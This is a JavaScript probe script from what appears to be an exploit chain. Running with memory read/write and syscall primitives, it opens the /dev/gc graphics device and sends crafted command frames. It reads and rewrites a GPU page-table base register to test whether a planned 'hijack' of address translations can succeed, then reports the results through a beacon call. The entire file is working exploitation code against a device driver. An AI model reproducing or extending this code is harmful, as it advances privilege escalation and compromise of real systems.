// probe301 — is it the SET packet or the value change that wedges the frame
// engine? Round 1 reads vmid1 PT base 0x28ed (via COPY_DATA -> oracle).
// Round 2 writes that same value back (a no-op SET), then copies it again.
//   after == before  -> SET accepted; changing the PT base is what kills the
//                       engine (translations), so the hijack must be last.
//   after == 0xff00000 -> even a no-op SET_CONFIG_REG wedges the ring, i.e. the
//                       injected block cannot write config registers at all.
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1, base = -1;
let fr1 = -2, setr = -2, flushr = -2, closer = -2, fr2 = -2, read2 = -2, before = 0, after = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
function setframe(src) {
  zero(F);
  ibtail(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function setset(reg, value) {
  zero(F);
  ibtail(F);
  write32(F + 0x04, 0xc0016800);
  write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value);
  write32(F + 0x10, 0xc0031000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    setframe(0x28ed);
    return [
      { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy0' },
      { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read0' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  setset(0x28ed, base);
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'setnoop' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy1' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read1' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) {
    fr1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    before = Number((u64(ro) >> 8n) & 0xffffffffn);
    base = before;
    return false;
  }
  setr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  flushr = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  closer = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  fr2 = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  read2 = v[5] === null ? -2 : Number(BigInt.asIntN(64, v[5]));
  after = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P301', `fd=${fd}|copy0=${fr1}|before=${h(before)}|set=${setr}|flush=${flushr}|close=${closer}|copy1=${fr2}|read1=${read2}|after=${h(after)}|e${e}`);
}
